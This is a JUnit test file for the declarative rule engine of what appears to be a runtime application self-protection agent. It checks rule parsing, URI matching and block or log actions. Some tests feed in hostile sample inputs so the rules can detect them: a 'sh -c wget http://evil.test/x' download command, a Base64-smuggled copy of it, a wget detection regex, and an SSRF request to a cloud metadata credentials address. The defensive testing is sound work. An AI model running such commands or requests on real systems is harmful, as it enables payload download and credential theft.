package io.ohmyrasp.agent.decision;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

import io.ohmyrasp.agent.config.StartupSettings;
import io.ohmyrasp.agent.semantic.SemanticConfig;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import java.util.Collections;
import java.util.List;
import java.util.Map;
import org.junit.jupiter.api.Test;

final class DeclarativeRuleEngineTest {

  private static String reportRule(String id, String source, String field, String expected) {
    return "{\"id\":\"" + id + "\",\"type\":\"declarative\",\"hook\":\"request\","
        + (source == null ? "" : "\"uriSource\":" + source + ",")
        + "\"when\":[{\"field\":\"" + field + "\",\"op\":\"equals\",\"value\":\"" + expected + "\"}]}";
  }

  @Test
  void uriSourcesRespectRuleOrderAndUseOneRouteForBothPredicateAndRequestArgument() {
    String raw = reportRule("raw", "\"container\"", "arg", "GET /original?page=1");
    String legacy = reportRule("legacy", null, "request.uri", "/view");
    DeclarativeRuleEngine engine = DeclarativeRuleEngine.fromControlAndPolicy(null, "{\"rules\":[" + raw + "," + legacy + "]}");
    DeclarativeRule.Context wrapper = new DeclarativeRule.Context("GET /view?page=1", true, "GET", "/view",
        "page=1", null, null, "", null, null);
    DeclarativeRule.Context nativeView = wrapper.withUri("/original", true);
    assertEquals("raw", engine.evaluate(SemanticConfig.HOOK_REQUEST, wrapper, nativeView, null).ruleId);
    assertEquals("legacy", engine.evaluate(SemanticConfig.HOOK_REQUEST, wrapper, null, null).ruleId);
    assertEquals(1L, engine.rules().get(0).unavailableUriEvaluations());
    DeclarativeRuleEngine reordered = DeclarativeRuleEngine.fromControlAndPolicy(null, "{\"rules\":[" + legacy + "," + raw + "]}");
    assertEquals("legacy", reordered.evaluate(SemanticConfig.HOOK_REQUEST, wrapper, nativeView, null).ruleId);
    DeclarativeRuleEngine changed = DeclarativeRuleEngine.fromControlAndPolicy(null, "{\"rules\":[" + raw.replace("container","wrapper") + "," + legacy + "]}");
    assertFalse(engine.sameRules(changed));
  }

  @Test
  void unknownViewsNeverBecomeWrapperRulesAndDetachedRequestsCanStillMatchMethodRules() {
    String raw = reportRule("raw", "\"unsupported\"", "request.uri", "/native");
    String wrongType = reportRule("number", "7", "request.uri", "/native");
    String uri = reportRule("view", null, "request.uri", "/native");
    String method = reportRule("method", null, "request.method", "GET");
    DeclarativeRuleEngine engine = DeclarativeRuleEngine.fromControlAndPolicy(null,
        "{\"rules\":[" + raw + "," + wrongType + "," + uri + "," + method + "]}");
    assertEquals(2, engine.size());
    assertFalse(DeclarativeRuleEngine.fromControlAndPolicy(null, "{\"rules\":[" + method + "]}").needsWrapperUri());
    DeclarativeRule.Context captured = new DeclarativeRule.Context("GET /native", true, "GET", "/native",
        "", null, null, "", null, null);
    DeclarativeRule.Context unobserved = captured.withUri(null, true, 12L);
    assertEquals("method", engine.evaluate(SemanticConfig.HOOK_REQUEST, unobserved, captured, null).ruleId);
    assertEquals(1L, engine.rules().get(0).unavailableUriEvaluations());
  }

  @Test
  void invalidConjunctionNeverTurnsIntoAPartialMatch() {
    String prefix = "{\"rules\":[{\"id\":\"sample_rule\",\"hook\":\"request\",\"type\":\"declarative\",";
    String valid = "{\"field\":\"arg.contains\",\"op\":\"==\",\"value\":\"sample\"}";
    assertEquals(1, DeclarativeRuleEngine.fromControlAndPolicy(null, prefix + "\"when\":[" + valid + "]}]}").size());
    assertFalse(DeclarativeRuleEngine.fromControlAndPolicy(null, prefix + "\"when\":[" + valid + ",{}]}]}").isActive());
    assertFalse(DeclarativeRuleEngine.fromControlAndPolicy(null, prefix + "\"when\":[" + valid
        + "],\"expression\":\"missing.field == 1\"}]}").isActive());
  }

  @Test
  void emptyEngineHasZeroHookMaskAndNeverMatches() {
    assertFalse(DeclarativeRuleEngine.EMPTY.isActive());
    assertEquals(0, DeclarativeRuleEngine.EMPTY.hookMask);
    assertFalse(DeclarativeRuleEngine.EMPTY.hasHook(SemanticConfig.HOOK_COMMAND));
    DeclarativeRule.Context ctx =
        new DeclarativeRule.Context(
            "anything", true, "GET", "/api", "", Collections.<String, String>emptyMap(),
            Collections.<String, List<String>>emptyMap(), "", null, null);
    assertNull(
        DeclarativeRuleEngine.EMPTY.evaluate(
            SemanticConfig.HOOK_COMMAND, ctx, ControlSnapshot.startup(StartupSettings.Mode.BLOCK)));
  }

  @Test
  void parsesCustomRulesFromControlDocumentWithDefaultLogActionAndExplicitBlock() {
    String json =
        "{"
            + "\"mode\":\"block\","
            + "\"revision\":7,"
            + "\"custom_rules\":["
            + "  {"
            + "    \"id\":\"zero_day_gadget_log\","
            + "    \"hook\":\"deserialization\","
            + "    \"when\":["
            + "      {\"field\":\"arg\",\"op\":\"contains\",\"value\":\"EvilGadget\"},"
            + "      {\"field\":\"stack\",\"op\":\"prefix\",\"value\":\"com.acme.rpc.\"}"
            + "    ]"
            + "  },"
            + "  {"
            + "    \"id\":\"zero_day_cmd_block\","
            + "    \"hook\":\"command\","
            + "    \"action\":\"block\","
            + "    \"confidence\":98,"
            + "    \"message\":\"Blocked 0-day command sink\","
            + "    \"outside_request\":true,"
            + "    \"arg_regex\":\"(?i)wget\\\\s+http://evil\\\\.test\","
            + "    \"request_uri_prefix\":\"/api/v1/export\","
            + "    \"request_correlated\":true"
            + "  },"
            + "  {"
            + "    \"id\":\"bad_regex_skipped\","
            + "    \"hook\":\"sql\","
            + "    \"arg_regex\":\"[unclosed\""
            + "  }"
            + "]"
            + "}";

    ControlDocument.Parsed parsed = ControlDocument.parse(json);
    assertEquals(2, parsed.customRules.size(), "malformed rule must be skipped without dropping valid ones");

    ControlSnapshot snap =
        ControlSnapshot.startup(StartupSettings.Mode.BLOCK)
            .apply(parsed, ControlSnapshot.startup(StartupSettings.Mode.BLOCK));
    DeclarativeRuleEngine engine = snap.declarativeRules;
    assertTrue(engine.isActive());
    assertTrue(engine.hasHook(SemanticConfig.HOOK_DESERIALIZATION));
    assertTrue(engine.hasHook(SemanticConfig.HOOK_COMMAND));
    assertFalse(engine.hasHook(SemanticConfig.HOOK_SQL));

    // 1. Stack + arg match on deserialization (default action = log)
    DeclarativeRule.Context deserMatch =
        new DeclarativeRule.Context(
            "com.acme.EvilGadget",
            true,
            "POST",
            "/rpc",
            "",
            Collections.<String, String>emptyMap(),
            Collections.<String, List<String>>emptyMap(),
            "",
            null,
            new String[] {"com.acme.rpc.Endpoint.handle", "java.io.ObjectInputStream.readObject"});
    DeclarativeRule.Match m1 =
        engine.evaluate(SemanticConfig.HOOK_DESERIALIZATION, deserMatch, snap);
    assertNotNull(m1);
    assertEquals("zero_day_gadget_log", m1.ruleId);
    assertFalse(m1.blocksByRule, "default action must be log");
    assertFalse(m1.outsideRequest);

    // Non-matching stack frame must NOT match
    DeclarativeRule.Context deserMiss =
        new DeclarativeRule.Context(
            "com.acme.EvilGadget",
            true,
            "POST",
            "/rpc",
            "",
            Collections.<String, String>emptyMap(),
            Collections.<String, List<String>>emptyMap(),
            "",
            null,
            new String[] {"org.apache.SafeLoader.load"});
    assertNull(engine.evaluate(SemanticConfig.HOOK_DESERIALIZATION, deserMiss, snap));

    // 2. Request-correlated Base64 parameter + URI prefix + regex on command (explicit block)
    String b64 = Base64.getEncoder().encodeToString("wget http://evil.test/x".getBytes(StandardCharsets.UTF_8));
    Map<String, List<String>> params =
        Collections.singletonMap("job", Collections.singletonList(b64));
    DeclarativeRule.Context cmdMatch =
        new DeclarativeRule.Context(
            "sh -c wget http://evil.test/x",
            true,
            "POST",
            "/api/v1/export/run",
            "",
            Collections.<String, String>emptyMap(),
            params,
            "",
            null,
            null);
    DeclarativeRule.Match m2 = engine.evaluate(SemanticConfig.HOOK_COMMAND, cmdMatch, snap);
    assertNotNull(m2);
    assertEquals("zero_day_cmd_block", m2.ruleId);
    assertTrue(m2.blocksByRule);
    assertTrue(m2.outsideRequest);
    assertEquals(98, m2.confidence);

    // Same command on wrong URI must NOT match
    DeclarativeRule.Context cmdWrongUri =
        new DeclarativeRule.Context(
            "sh -c wget http://evil.test/x",
            true,
            "POST",
            "/healthz",
            "",
            Collections.<String, String>emptyMap(),
            params,
            "",
            null,
            null);
    assertNull(engine.evaluate(SemanticConfig.HOOK_COMMAND, cmdWrongUri, snap));
  }

  @Test
  void parsesDeclarativeRulesFromCloudPolicyAndHonorsPerRuleAlgorithmDisable() {
    String policyJson =
        "{"
            + "\"version\":3,"
            + "\"status\":\"active\","
            + "\"rules\":["
            + "  {\"id\":\"builtin_1\",\"hook\":\"sql\",\"algorithm\":\"sql_userinput\",\"expression\":\"algorithm == \\\"sql_userinput\\\"\"},"
            + "  {\"id\":\"cloud_cve_2026_0001\",\"type\":\"declarative\",\"hook\":\"ssrf\",\"action\":\"block\","
            + "   \"expression\":\"arg.contains == \\\"169.254.170.2\\\" && request.header.x-forwarded-for contains \\\"10.\\\"\"}"
            + "]"
            + "}";
    String controlJson =
        "{"
            + "\"mode\":\"block\","
            + "\"policy\":\"" + policyJson.replace("\\", "\\\\").replace("\"", "\\\"") + "\","
            + "\"algorithms\":{\"cloud_cve_2026_0001\":true}"
            + "}";

    ControlSnapshot startup = ControlSnapshot.startup(StartupSettings.Mode.BLOCK);
    ControlSnapshot active = startup.apply(ControlDocument.parse(controlJson), startup);
    assertEquals(1, active.declarativeRules.size());
    assertTrue(active.declarativeRules.hasHook(SemanticConfig.HOOK_SSRF));
    assertFalse(active.declarativeRules.hasHook(SemanticConfig.HOOK_SQL));

    DeclarativeRule.Context ctx =
        new DeclarativeRule.Context(
            "http://169.254.170.2/v2/credentials",
            true,
            "GET",
            "/proxy",
            "",
            Collections.singletonMap("x-forwarded-for", "10.0.0.9"),
            Collections.<String, List<String>>emptyMap(),
            "",
            null,
            null);
    DeclarativeRule.Match match = active.declarativeRules.evaluate(SemanticConfig.HOOK_SSRF, ctx, active);
    assertNotNull(match);
    assertEquals("cloud_cve_2026_0001", match.ruleId);
    assertTrue(match.blocksByRule);

    // Disabling the declarative rule via algorithms map suppresses it cleanly.
    String disabledJson = controlJson.replace("\"cloud_cve_2026_0001\":true", "\"cloud_cve_2026_0001\":false");
    ControlSnapshot disabled = active.apply(ControlDocument.parse(disabledJson), startup);
    assertNull(disabled.declarativeRules.evaluate(SemanticConfig.HOOK_SSRF, ctx, disabled));
    assertTrue(disabled.generation > active.generation);
  }
}
